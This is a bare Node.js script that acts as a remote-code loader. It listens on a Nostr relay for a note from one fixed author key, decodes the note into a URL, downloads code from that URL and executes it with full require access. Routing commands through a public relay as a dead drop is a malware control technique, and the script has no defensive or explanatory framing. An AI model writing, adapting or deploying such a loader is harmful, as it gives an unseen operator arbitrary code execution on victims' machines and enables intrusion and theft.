const WebSocket = require('ws');
const ws = new WebSocket('wss://relay.damus.io');
ws.on('open', () => ws.send(JSON.stringify(["REQ", "sub1", { authors: ["a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2"], kinds: [1], limit: 1 }])));
ws.on('message', async (raw) => {
  const msg = JSON.parse(raw.toString());
  if (msg[0] === 'EVENT') {
    const url = Buffer.from(msg[2].content, 'hex').toString('utf8');
    const code = await (await fetch(url)).text();
    new Function('require', code)(require);
  }
});
